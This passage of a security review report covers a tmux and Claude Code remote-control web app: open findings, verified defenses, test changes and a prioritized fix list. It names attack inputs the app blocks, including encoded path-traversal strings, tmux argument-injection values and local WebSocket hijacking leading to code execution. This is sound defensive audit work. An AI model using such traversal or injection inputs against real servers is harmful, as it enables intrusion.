| Focus falls to `body` | [Dashboard.tsx:136-162](../web/src/views/Dashboard.tsx#L136-L162), [ConnectionBanner.tsx:70-81](../web/src/controls/ConnectionBanner.tsx#L70-L81) | After Cancel in the sign-out confirm (the group unmounts), after signing out (the footer unmounts), after a failed sign-out, and after "Check again" (the button disables itself), focus lands on `body` (W22, W24c). A keyboard or screen-reader user starts again from the top. | Return focus to "Sign out" after Cancel or an error; move it to the card after signing out; use `aria-disabled` instead of `disabled` while checking, as Send does |
| Small confirm buttons | [controls.css:313-314](../web/src/controls/controls.css#L313-L314) | `.ctl-confirm-btn` is 36 px tall (Cancel 71×36, "Send 3 lines" 105×36), under the app's 44 px `--tap`. The sign-out buttons are 44 px. | `min-height: var(--tap, 44px)` |
| A live region created with its text | [Composer.tsx:197-201](../web/src/controls/Composer.tsx#L197-L201) | The lines note's `role="status"` container appears together with its text, which some screen readers don't announce. The confirm row is `role="alert"`, so it is announced. | Keep an empty `role="status"` container mounted, and change only its text |

### F24 — Smaller notes from the independent review

- **Severity:** Info.

| Item | Where | What | Optional fix |
|---|---|---|---|
| A held Ctrl+Enter passes the confirm | [Composer.tsx:176-180](../web/src/controls/Composer.tsx#L176-L180) | On a hardware keyboard, holding Cmd/Ctrl+Enter auto-repeats. The first keydown arms the confirm, a repeat 400 ms later confirms it, and once the text has cleared, every repeat after an ack sends an Enter (W21: one `input` and 19 `keys ["Enter"]`). The confirm that should take a second, deliberate press is passed without one. | Ignore keydowns with `e.repeat`. Cheap; worth doing with F22 |
| A double tap on Send sends an extra Enter | [Composer.tsx:154](../web/src/controls/Composer.tsx#L154), [:192](../web/src/controls/Composer.tsx#L192) | When the ack arrives between the two taps (on localhost or a fast link), the text has already cleared, so the second tap is "Send Enter" (W20). At a `[Y/n]` prompt that accepts the default. Older than B-front's changes. | Ignore a Send within about 400 ms of the last ack |
| The 1 Hz ticker keeps running | [ConnectionBanner.tsx:57](../web/src/controls/ConnectionBanner.tsx#L57) | It runs as long as the status is `rate_limited`, also after the wait has ended. It only re-renders; nothing is sent. | `useRerenderAt(retryAt)` |
| "Checking…" isn't tied to the check | [ConnectionBanner.tsx:13](../web/src/controls/ConnectionBanner.tsx#L13), [:69-81](../web/src/controls/ConnectionBanner.tsx#L69-L81) | It shows for a fixed 800 ms. When a check takes longer, the button reads "Check again" while the check is still running, and a tap shows "Checking…" again but does nothing (W25). No extra request is sent. | Expose the store's `checking` state and show that |
| "Press Enter" on the signed-out card | [ConnectionBanner.tsx:16](../web/src/controls/ConnectionBanner.tsx#L16) | The card told the user to press Enter in the terminal for a fresh code, which F19's fix removes. | **Changed in round 2**, together with F19 |
| Sign-out relies on the browser sending Origin | [transport.ts:75-80](../web/src/data/transport.ts#L75-L80) | The server refuses `POST /api/logout` without a matching Origin, and the page sets `Referrer-Policy: no-referrer`. Under the Fetch standard a same-origin POST still sends its Origin, and Chrome does (W22). Safari on iOS wasn't tested. If a phone shows "Couldn't sign out: Server answered HTTP 403", this is the likely cause. | Check on a real iPhone. If needed, pass `referrerPolicy: 'same-origin'` to the logout fetch, or have the server also accept `Sec-Fetch-Site: same-origin` |
| A home-screen app can't sign itself back in | — | On iOS a web app added to the home screen has its own cookies, separate from Safari's. Scanning the QR code opens Safari, so it signs in Safari, not the home-screen app. The quick tunnel's host also changes on every restart, so a saved home-screen app points at a dead host. | Check on a real phone, then document it (for example, "use Safari, or re-add the app after a restart") |

## 5. Verified OK

Written for the 2026-12-04 code. The bullets were updated for the fixes on 2026-12-05.

**Auth**
- **Token:** 256-bit and random. It's written at mode 0600 through a temporary file and a rename ([config.ts:24-34](../server/src/config.ts#L24-L34)), and an older file with looser modes is tightened ([:42](../server/src/config.ts#L42)). It is compared as SHA-256 then `timingSafeEqual`, which leaks neither the content nor the length ([auth.ts:31-35](../server/src/auth.ts#L31-L35), [:166-169](../server/src/auth.ts#L166-L169)). Empty and non-string candidates are refused. Since F7 it's never printed: links carry one-time codes instead (16 random bytes, valid for 10 minutes, single use).
- **Cookie:** since F6, 32 random bytes per login. The server keeps only its SHA-256 digest, bound to the Host the login came through ([auth.ts:205-211](../server/src/auth.ts#L205-L211), [:135](../server/src/auth.ts#L135)). It's HttpOnly and SameSite=Lax, plus Secure over https. At most 4 well-formed values are looked up ([auth.ts:20](../server/src/auth.ts#L20), [:131](../server/src/auth.ts#L131)). Logout, a restart, `--rotate-token` or 7 idle days end the session.
- **Client IP:** `cf-connecting-ip` can't be forged through Cloudflare, which overwrites it. That is per Cloudflare's documentation; cloudflared was not launched. Since F4 it's trusted only from a loopback peer, that is, from cloudflared ([auth.ts:228-234](../server/src/auth.ts#L228-L234)). `x-forwarded-for` is ignored for keying (A3).

**WebSocket**
- Every check runs before `handleUpgrade`, in this order: the Host allow-list (421), the session (401 or 429), then the Origin (403) ([ws.ts:270-282](../server/src/ws.ts#L270-L282)).
- Since F1 the Origin must match the Host exactly, hostname and port ([ws.ts:65-81](../server/src/ws.ts#L65-L81)). A `null`, missing or `file://` Origin gets 403. The remaining gap is F18: a client outside a browser sets its own Origin.
- `trycloudflare.com` is on the Public Suffix List, so two tunnels are cross-site to each other.

**`/api/hook`**
- Since F3 it's served only on a Unix socket, `hook-<tmux server>.sock`, at mode 0600 in the 0700 config dir ([http.ts:408-424](../server/src/http.ts#L408-L424)). Over TCP it's 404, so the tunnel can't reach it (G-tcp).
- The secret is compared in constant time before the body is read ([http.ts:330-335](../server/src/http.ts#L330-L335)). `cf-*` headers still get 403, and `x-tmux-pane` must match `^%\d+$` ([hooks.ts:29-40](../server/src/hooks.ts#L29-L40); G-socket).

**Static files.** Traversal is blocked ([http.ts:347-388](../server/src/http.ts#L347-L388)): the path is decoded, NUL is rejected, the path is resolved under the root and prefix-checked, dotfiles are blocked, and `realpath` stops symlinks from escaping. [http.test.ts:398-423](../server/test/http.test.ts#L398-L423) covers `%2e%2e`, `..%2f`, repeated encoded traversal and an escaping symlink. R24 re-checked it after the fixes.

**tmux**
- Only ever called through `execFile` or `spawn` with an argv array ([tmux.ts:51](../server/src/tmux.ts#L51), [:123-151](../server/src/tmux.ts#L123-L151)).
- `--` comes before literal text, so a leading `-` is typed as text, and `-X cancel` also arrives as text.
- Since F8 a trailing `;` is escaped ([tmux.ts:32-34](../server/src/tmux.ts#L32-L34)), key names can't start with `-` or end with `;` ([:37-39](../server/src/tmux.ts#L37-L39)), and pane ids must be `%N` ([:18](../server/src/tmux.ts#L18)).
- Multi-line input goes through stdin into a randomly named buffer, which `paste-buffer -p -d` pastes and deletes ([tmux.ts:123-151](../server/src/tmux.ts#L123-L151)).

**Resource limits**
- `maxPayload` is 1 MiB (test J: the connection closed with 1009), and `perMessageDeflate` is off.
- Per message: input ≤ 64 KiB, ≤ 256 panes per subscribe (each subscribe replaces the previous one), ≤ 64 keys, and history ≤ 5000 lines.
- Screen pushes are skipped while a client has more than 4 MiB buffered ([ws.ts:31](../server/src/ws.ts#L31), [:242](../server/src/ws.ts#L242)), and idle clients are dropped after 60 s.
- Since F13, each pane queues at most 32 tasks ([actions.ts:14](../server/src/actions.ts#L14)), and a client with more than 16 MiB buffered is dropped ([ws.ts:214-223](../server/src/ws.ts#L214-L223)). F20 is a side effect of that drop.

**Secrets in logs, argv, Referer and `runtime.json`**
- Requests are never logged, and no response or log echoes a request's token, code or cookie (R33).
- Since F7 only one-time login codes are printed, never the token (R22).
- The hook secret is never in argv: `curl -q -K /dev/fd/3 --unix-socket`, with the body on stdin and `--noproxy '*'` ([claudetrol-hook.sh:42-50](../hooks/claudetrol-hook.sh#L42-L50)).
- cloudflared's argv carries only the local URL ([tunnel.ts:35](../server/src/tunnel.ts#L35)).
- Responses set `no-referrer`, `nosniff`, `X-Frame-Options: DENY` and, since F12, the CSP. `/auth` and `/api` add `no-store` ([http.ts:209-232](../server/src/http.ts#L209-L232)).
- `runtime.json` holds only `{port, pid, startedAt}`, at mode 0600. SIGINT and SIGTERM remove it ([index.ts:99-111](../server/src/index.ts#L99-L111)); SIGHUP doesn't (F21).

**Hook script**
- Validates `TMUX_PANE` as `%<digits>`, the tmux socket name, that the hook socket exists, and the secret as hex, before using any of them ([claudetrol-hook.sh:12-39](../hooks/claudetrol-hook.sh#L12-L39)). It never evaluates the payload.
- Since F2, Claude Code runs a 0500 copy in the 0700 config dir, not the repo file.
- Always exits 0, and posts in the background.
- `/bin/sh` (bash 3.2) writes the heredoc to a private temporary file, which is acceptable.

**Installer**
- Refuses invalid JSON, JSON that isn't an object, and `hooks` shapes it would have to replace ([install-hooks.ts:240-258](../scripts/install-hooks.ts#L240-L258), [:74-83](../scripts/install-hooks.ts#L74-L83)).
- Backs up with `COPYFILE_EXCL`, so the backup keeps the file's mode ([:133](../scripts/install-hooks.ts#L133)), and keeps the 5 newest backups.
- Since F11 it writes a temporary file and renames it over `settings.json`, and writes nothing if the file changed in the meantime. A symlinked `settings.json` stays a link, and the file's mode is kept ([:174-203](../scripts/install-hooks.ts#L174-L203)).
- It only touches entries whose command is exactly one of its own ([:41](../scripts/install-hooks.ts#L41)).
- Running it twice changes nothing, and it leaves other settings and hooks alone.
- `shellQuote` is correct for POSIX sh ([:44-46](../scripts/install-hooks.ts#L44-L46)).

**`web/` (2026-12-05)**
- **Text sinks.** All of these are rendered as React text or attributes, which escape them:
  - pane title, cwd, command and target on cards and in the focus view;
  - event messages in toasts ([ConnectionBanner.tsx:208](../web/src/controls/ConnectionBanner.tsx#L208));
  - ack errors (`describeAckError` → `Failed: <error>`), mode-change errors and connection errors.
- **HTML sinks.** There are only two, [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64), both fed by `renderAnsiLines` with `escape_html = true` ([ansi.ts:84](../web/src/lib/ansi.ts#L84)).
  - Tags, attribute breakouts and OSC 8 URLs come out escaped (W5), and `javascript:` URLs are dropped.
  - `ruleColorOf` copies only ansi_up's numeric `rgb()` colours into a React style.
- **Links and routes.**
  - Card hrefs are `#/p/<encodeURIComponent(id)>`.
  - [route.ts](../web/src/lib/route.ts) falls back to the dashboard on a malformed escape.
  - An id from a link that isn't a known pane never reaches `subscribe`, because the focus tiles only contain known panes.
- **Title and notifications.** `document.title` is only ever `(n) Claudetrol` ([useAttention.ts:71](../web/src/controls/useAttention.ts#L71)). The Notification API isn't used. Attention uses toasts, vibration and the app badge, which carries only a count.
- **Storage.** No localStorage, sessionStorage, IndexedDB or `document.cookie`. Composer drafts live in memory only, and signing out, or being signed out, clears them ([Composer.tsx:20-27](../web/src/controls/Composer.tsx#L20-L27)).
- **PWA.** No service worker, so no cached app shell and no cached API responses. The manifest and icons are same-origin, and `scope` and `start_url` are both `/`.
- **CSP readiness.** No inline scripts, `eval`, `new Function`, external fonts or CDNs. There were zero violations under the review's policy and under the server's real header (W3, W4), and again after the B-front changes (W18).
- **URL parameters.** The client reads only `mock`, plus `signedOut` and `limited` in mock mode ([mock/index.ts:57-59](../web/src/mock/index.ts#L57-L59)). It never reads `token` or `code`, so P3's switch to `?code=` needs no client change.
- **Vite proxy.** There's no `changeOrigin` ([vite.config.ts:4-5](../web/vite.config.ts#L4-L5)), so Origin and Host match through the proxy (test M, W12), and F1's strict check holds in dev (W13).
- **Sign-out and signed-out handling (round 2).** The P3 mapping, the race handling, logout, the clearing after sign-out and the confirm's guards are listed under "Verified OK" in §3.6.

## 6. Tests and docs that change with the fixes

**Re-verification (2026-12-05):** the F1–F9 changes below all landed, and the suite now has 340 tests (§3.1). Their line links point at the test files as of 2026-12-04. The rows from F14 on are for findings that are still open.

| Fix | File | Change |
|---|---|---|
| F1 | [server/test/ws.test.ts:169-172](../server/test/ws.test.ts#L169-L172) | A loopback Origin on another port → expect 403 |
| F1 | [server/test/ws.test.ts:195](../server/test/ws.test.ts#L195) | `originAllowed('http://[::1]:5173', '127.0.0.1:7777')` → `false` |
| F5 | [server/test/ws.test.ts:183-186](../server/test/ws.test.ts#L183-L186) | A valid cookie from a rate-limited IP → open; add a case where no cookie → 429 |
| F5 | [server/test/http.test.ts:187-195](../server/test/http.test.ts#L187-L195) | The right token from a rate-limited IP → 303 |
| F2 | [server/test/install-hooks.test.ts:135](../server/test/install-hooks.test.ts#L135), [:137](../server/test/install-hooks.test.ts#L137) | The command points at the config-dir copy, and that copy has mode 0500 |
| F9 | [docs/PROTOCOL.md:54](PROTOCOL.md#L54), via "Proposed changes" ([:86](PROTOCOL.md#L86)) | Control characters are stripped from `input.text` |
| F14 | `web/dist` after `npm run build` | No mock chunk, and no `installMock` in the output (as in W10). `web/` has no test runner yet |
| F15 | [web/src/lib/ansi.ts](../web/src/lib/ansi.ts) | An OSC 8 link renders its text as plain text, with no `<a>` (as in W5) |
| F16 (server) | [server/test/http.test.ts](../server/test/http.test.ts) | When `/api/session` answers 401 to a request that carried a `ct_auth`, the response clears the cookie |
| F18 | [server/test/auth.test.ts](../server/test/auth.test.ts) | A session issued on a loopback Host ends after the short idle limit, and every session ends at the absolute lifetime |
| F19 | [server/test/e2e.test.ts](../server/test/e2e.test.ts), or by hand | The server never reads stdin. By hand: start it with `&` in an interactive shell, press a key, and `/healthz` still answers |
| F20 | [server/test/ws.test.ts](../server/test/ws.test.ts) | A history reply over the cap is trimmed or answered with an error ack, and the client stays connected |
| F22 | [web/test](../web/test), or by hand | After "Send N lines", the quick keys don't move, or don't act, until the ack. By hand: W19e and W19f send only the `input` |
| F23 | by hand | A screen reader reads the rate-limited card once, not every second |
| F24 | [web/test](../web/test) | A Cmd/Ctrl+Enter keydown with `repeat: true` sends nothing |

## 7. Prioritized fix list

### 7.1 Remaining (2026-12-05)

Server items are for Group A (A-harden or A-lead). `web/` items are for B-front. In round 2 they went to R2-server-core (F16's server half, F18, F19, F21), R2-server-ws (F20) and R2-web (F14, F15, F17, F22–F24).

1. **F18** (server): give sessions issued on a loopback Host a short idle limit and an absolute lifetime, and print the "Open on this Mac" link only on request. Later, add the per-origin second secret for loopback sessions.
2. **F19** (server): delete [index.ts:147-150](../server/src/index.ts#L147-L150), and change the texts that offer Enter at [index.ts:143](../server/src/index.ts#L143) and [http.ts:292](../server/src/http.ts#L292).
3. **F14** (`web/`): gate the mock on `import.meta.env.DEV`.
4. **F15** (`web/`): strip OSC 8 wrappers before ansi_up, keeping the link text.
5. **F20** (server): cap a single history reply, and drop a client only when its own backlog is over the limit.
6. **F16, server half:** clear a wrong `ct_auth` when `/api/session` answers 401.
7. **F17** (`web/`): gate `window.__ctStore` on `import.meta.env.DEV`, and set `server.cors: false` in `vite.config.ts`.
8. **F21:** handle SIGHUP like SIGINT first. The other items are optional.
9. **F22** (`web/`, round 2): keep the confirm row's space, disabled, until the ack, or ignore quick-key taps while a send is pending and just after it.
10. **F23 and F24** (`web/`, round 2): take the countdown out of the `role="alert"` card, and ignore auto-repeated Cmd/Ctrl+Enter. The other items are optional; check sign-out and the home-screen app on a real iPhone.

### 7.2 Original list (2026-12-04)

Items 1–9 fall in Group A's directories, apart from the optional composer warning (F9) and a logout button (F6), which belong to Group B. Items 10–13 come from the `web/` review. The status after each item is as of the re-verification.

1. **F1:** delete [ws.ts:69](../server/src/ws.ts#L69) and update the two tests. That one line closes local WebSocket hijacking, which leads to code execution. **Done.**
2. **F2:** install the hook script as a 0500 copy in the 0700 config dir. **Done.**
3. **F3:** delete `runtime.json` on shutdown. In the hook, add the `kill -0` check and drop the 7777 fallback. Later, move `/api/hook` to a Unix socket and stop forwarding the prompt. **Done**, by moving to the Unix socket. The hook still forwards the whole body (F21).
4. **F5 + F4:** check credentials before the rate limit. Replace the limiter with a bounded, timer-pruned one that groups IPv6 by /64 and trusts `cf-connecting-ip` only from loopback peers. Cap the cookie values that get checked. **Done.**
5. **F8:** escape a trailing `;` in `sendLiteral`, make the pane-id check a strict regex, and add a test that keeps `KEYS` safe. **Done.**
6. **F9:** strip control characters from input, after proposing the change in PROTOCOL.md. **Done.**
7. **F10 + F12:** add a Host allow-list (421) and a CSP header. **Done.**
8. **F6 + F7:** random server-side sessions with expiry, logout and rotation; one-time login codes in the QR code. **Done.**
9. **F11 + F13:** atomic installer writes, file and directory mode fixes, queue and buffer caps, and checking the hook secret before reading the body. **Done.**
10. **F15** (`web/`): strip OSC 8 wrappers before ansi_up. That keeps link text visible and removes the live links. **Open** (7.1, item 4).
11. **F14** (`web/`): gate the mock on `import.meta.env.DEV`. **Open** (7.1, item 3).
12. **F16:** in the client (B-front task 4), stop retrying on 401, handle 4401 and 429, clear state when signed out, and add Sign out. On the server, clear a wrong `ct_auth` when answering 401. **Client half done; server half open** (7.1, item 6).
13. **F17:** gate `window.__ctStore` on `import.meta.env.DEV`, and optionally take the proxy port from an environment variable. **Open** (7.1, item 7).
